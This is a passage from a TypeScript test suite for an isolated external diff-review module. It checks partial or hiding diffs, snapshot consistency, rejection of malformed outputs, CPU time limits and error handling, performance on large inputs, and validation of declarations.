      review("[{ domain: 'ext', kind: 'text', elementId: 'a', property: 'title' }]"),
      {
        items: [
          { key: 'a', title: 'First' },
          { key: 'b', title: 'Second' },
        ],
      },
      {
        items: [
          { key: 'a', title: 'Renamed' },
          { key: 'b', title: 'Changed' },
        ],
      },
    );
    if (!partial.ok) throw new Error(partial.reason);
    expect(partial.semantic).toMatchObject({ status: 'unverified', reason: 'hides-changes' });
  });

  it('counts the same snapshot the module saw', async () => {
    const b = structuredClone(before);
    const a = structuredClone(after);
    const pending = summarizeExternal(kind, review(honest), b, a);
    a.items.push({ id: 'c', title: 'Late' });
    a.items.splice(1, 1); // drop b, which the module's diff names
    const result = await pending;
    if (!result.ok) throw new Error(result.reason);
    expect(formatChangeSummary(result.summary)).toBe('1項目を追加・1項目を修正');
    expect(result.semantic).toMatchObject({ status: 'verified' });
  });

  it("reports a malformed or hostile diff as failed, beside OEP's own summary", async () => {
    const cases: [string, string][] = [
      ['export function review() { return { changes: "all" }; }', 'invalid-output'],
      [
        "export function review() { return { changes: [{ domain: 'x', kind: 'exploded', elementId: 'a', property: '' }] }; }",
        'invalid-output',
      ],
      [
        "export function review() { return { changes: [{ domain: 'x', kind: 'text', elementId: 'x'.repeat(2000), property: '' }] }; }",
        'invalid-output',
      ],
      [
        "export function review() { return { changes: Array.from({ length: 10001 }, (_, i) => ({ domain: 'x', kind: 'text', elementId: 'e' + i, property: '' })) }; }",
        'invalid-output',
      ],
      ['export function review() { for (;;) {} }', 'time-limit'],
      ["export function review() { throw new Error('" + SECRET + "'); }", 'threw'],
    ];
    for (const [source, reason] of cases) {
      const result = await summarizeExternal(kind, module(source, ['review']), before, after, {
        cpuMs: 300,
      });
      if (!result.ok) throw new Error(result.reason);
      expect(result.semantic, source.slice(0, 60)).toEqual({ status: 'failed', reason });
      expect(formatChangeSummary(result.summary)).toBe('1項目を追加・1項目を修正');
    }
  }, 30_000);

  it('keeps the Host responsive on large contents and a large diff within the limits', async () => {
    const items = (n: number, tag: string) =>
      Array.from({ length: n }, (_, i) => ({
        id: `item-${i}`,
        title: `${tag} ${i}`,
        note: 'x'.repeat(20),
      }));
    const big = {
      before: { items: items(18_000, 'before') },
      after: { items: items(18_000, 'after') },
    };
    const changes = JSON.stringify(
      Array.from({ length: 4_500 }, (_, i) => ({
        domain: 'x',
        kind: 'text',
        elementId: `missing-${i}`,
        property: 'title',
      })),
    );
    const started = Date.now();
    const result = await summarizeExternal(kind, review(changes), big.before, big.after);
    const elapsed = Date.now() - started;
    if (!result.ok) throw new Error(result.reason);
    expect(result.semantic).toMatchObject({ status: 'unverified', reason: 'unknown-members' });
    expect(result.summary.units[0]).toMatchObject({ unit: 'item', changed: 18_000 });
    // Counting on the Host stays well under the isolated call's own wall limit.
    expect(elapsed).toBeLessThan(5_000);
    // Real member IDs in the diff (every one checked against the contents) as well.
    const real = JSON.stringify(
      Array.from({ length: 9_000 }, (_, i) => ({
        domain: 'x',
        kind: 'text',
        elementId: `item-${i}`,
        property: 'title',
      })),
    );
    const t2 = Date.now();
    const partial = await summarizeExternal(kind, review(real), big.before, big.after);
    expect(Date.now() - t2).toBeLessThan(5_000);
    expect(partial.ok && partial.semantic).toMatchObject({
      status: 'unverified',
      reason: 'hides-changes',
    });
  }, 60_000);

  it('checks the declaration and the diff shape', () => {
    expect(
      externalDisplayProblems({
        family: 'document',
        units: [{ id: 'x', label: { ja: 'x', en: 'x' }, sampleMember: () => 1 }],
      }),
    ).toEqual(['an external declaration holds no functions']);
    expect(externalDisplayProblems({ family: 'nope' })).toEqual(['unknown family nope']);
    // Malformed JSON shapes are problems, never a throw.
    for (const bad of [
      { family: 'document', units: {} },
      { family: 'document', units: [null] },
      { family: 'document', units: [{ id: 'x', label: null }] },
      { family: 'document', preview: 'image' },
      { family: 'document', preview: { capability: 'image', inputs: [1] } },
    ])
      expect(externalDisplayProblems(bad), JSON.stringify(bad)).not.toEqual([]);
    expect(() =>
      isolatedKindDisplay(
        { ...declaration, preview: { capability: 'image' } },
        module('', ['outline']),
      ),
    ).toThrow('image preview needs image()');
    expect(checkedExternalDiff({ changes: [] })).toEqual({ changes: [], view: [], fallback: [] });
    expect(checkedExternalDiff({ changes: [], fallback: [{ path: 1 }] })).toBeUndefined();
  });
});
